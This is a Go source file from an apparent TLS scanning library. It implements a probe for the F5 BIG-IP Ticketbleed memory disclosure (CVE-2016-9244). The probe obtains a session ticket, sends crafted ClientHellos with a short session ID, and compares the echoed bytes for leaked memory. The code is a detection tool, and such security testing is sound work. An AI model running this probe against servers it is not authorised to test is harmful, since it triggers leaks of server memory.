package tlsx

import (
	"bytes"
	"crypto/tls"
	"net"
	"sync"
	"time"
)

// TicketbleedResult reports the outcome of the Ticketbleed test (CVE-2016-9244).
type TicketbleedResult struct {
	HasTicket  bool // the server issued a session ticket (precondition)
	Vulnerable bool // a crafted session id was echoed with differing memory
}

// ticketSID is the short, known legacy_session_id the probe sends. A vulnerable
// F5 BIG-IP echoes it back inside a full 32-byte session id, padding the
// remainder with uninitialised memory that differs between connections.
var ticketSID = []byte{0x00, 0x0B, 0xAD, 0xC0, 0xDE, 0x00}

// ProbeTicketbleed tests for the F5 Ticketbleed memory disclosure. It first
// obtains a real session ticket (via a crypto/tls handshake, sniffing the
// plaintext NewSessionTicket), then opens three connections resuming with that
// ticket plus a short session id, and checks whether the echoed session ids
// carry differing memory fragments.
func ProbeTicketbleed(t Target) (*TicketbleedResult, error) {
	ticket, version, err := retrieveSessionTicket(t)
	if err != nil {
		return nil, err
	}
	if len(ticket) == 0 {
		return &TicketbleedResult{HasTicket: false}, nil
	}

	var memories [][]byte
	for i := 0; i < 3; i++ {
		sid, ok, err := ticketbleedExchange(t, version, ticket)
		if err != nil || !ok {
			// A TLS alert / closed connection / non-echoed id => not vulnerable.
			return &TicketbleedResult{HasTicket: true, Vulnerable: false}, nil
		}
		if len(sid) != 32 || !bytes.HasPrefix(sid, ticketSID) {
			// Server did not echo our short id into a 32-byte session id.
			return &TicketbleedResult{HasTicket: true, Vulnerable: false}, nil
		}
		memories = append(memories, sid[len(ticketSID):])
	}
	// Vulnerable if the trailing (leaked) bytes differ across all three.
	vuln := !bytes.Equal(memories[0], memories[1]) && !bytes.Equal(memories[1], memories[2])
	return &TicketbleedResult{HasTicket: true, Vulnerable: vuln}, nil
}

// ticketbleedExchange sends one crafted ClientHello (short session id + ticket)
// and returns the session id echoed in the ServerHello.
func ticketbleedExchange(t Target, version Version, ticket []byte) (sid []byte, ok bool, err error) {
	c, err := sendClientHello(t, &HelloOpts{
		Version:        version,
		Ciphers:        ticketbleedCiphers(),
		ServerName:     t.ServerName,
		SessionID:      ticketSID,
		SessionTicket:  ticket,
		OfferHeartbeat: true,
	})
	if err != nil {
		return nil, false, err
	}
	defer c.close()
	sh, err := readServerHello(c)
	if err != nil {
		return nil, false, nil
	}
	return sh.sessionID, true, nil
}

// retrieveSessionTicket completes a TLS 1.2 handshake with crypto/tls and
// returns the session ticket the server issued (empty if none), by sniffing the
// plaintext NewSessionTicket handshake message off the wire.
func retrieveSessionTicket(t Target) (ticket []byte, version Version, err error) {
	raw, err := DialSTARTTLS(t)
	if err != nil {
		return nil, 0, err
	}
	timeout := t.Timeout
	if timeout <= 0 {
		timeout = defaultTimeout
	}
	_ = raw.SetDeadline(time.Now().Add(timeout))
	sniff := &sniffConn{Conn: raw}

	cfg := &tls.Config{
		InsecureSkipVerify: true,
		ServerName:         t.ServerName,
		MinVersion:         tls.VersionTLS10,
		MaxVersion:         tls.VersionTLS12, // ticketbleed is a <=TLS1.2 bug
		ClientSessionCache: tls.NewLRUClientSessionCache(4),
	}
	conn := tls.Client(sniff, cfg)
	if err := conn.Handshake(); err != nil {
		conn.Close()
		return nil, 0, nil // no usable handshake => treat as no ticket
	}
	version = Version(conn.ConnectionState().Version)
	conn.Close()
	return extractNewSessionTicket(sniff.buf.Bytes()), version, nil
}

// extractNewSessionTicket scans a captured plaintext record stream for a
// NewSessionTicket handshake message (type 4) that appears before the server's
// ChangeCipherSpec, and returns the ticket bytes it carries.
func extractNewSessionTicket(stream []byte) []byte {
	var hs []byte
	p := stream
	for len(p) >= 5 {
		typ := p[0]
		length := int(p[3])<<8 | int(p[4])
		if 5+length > len(p) {
			break
		}
		body := p[5 : 5+length]
		p = p[5+length:]
		switch typ {
		case recChangeCipherSpec:
			// Everything after this is encrypted; stop.
			p = nil
		case recHandshake:
			hs = append(hs, body...)
		}
		if p == nil {
			break
		}
	}
	for _, m := range splitHandshake(hs) {
		if m.typ != hsNewSessionTicket || len(m.body) < 6 {
			continue
		}
		tl := int(m.body[4])<<8 | int(m.body[5])
		if 6+tl <= len(m.body) {
			return append([]byte(nil), m.body[6:6+tl]...)
		}
	}
	return nil
}

// sniffConn wraps a net.Conn and records every byte read from the server, so
// the plaintext TLS 1.2 handshake can be inspected after crypto/tls finishes.
type sniffConn struct {
	net.Conn
	mu  sync.Mutex
	buf bytes.Buffer
}

func (s *sniffConn) Read(p []byte) (int, error) {
	n, err := s.Conn.Read(p)
	if n > 0 {
		s.mu.Lock()
		s.buf.Write(p[:n])
		s.mu.Unlock()
	}
	return n, err
}

// ticketbleedCiphers returns a broad TLS 1.2 cipher list for the probe.
func ticketbleedCiphers() []CipherID {
	return []CipherID{
		{0xc0, 0x2f}, {0xc0, 0x30}, {0xc0, 0x2b}, {0xc0, 0x2c},
		{0xc0, 0x13}, {0xc0, 0x14}, {0xc0, 0x09}, {0xc0, 0x0a},
		{0x00, 0x9c}, {0x00, 0x9d}, {0x00, 0x2f}, {0x00, 0x35},
		{0x00, 0x3c}, {0x00, 0x3d}, {0x00, 0x0a}, {0x00, 0xff},
	}
}
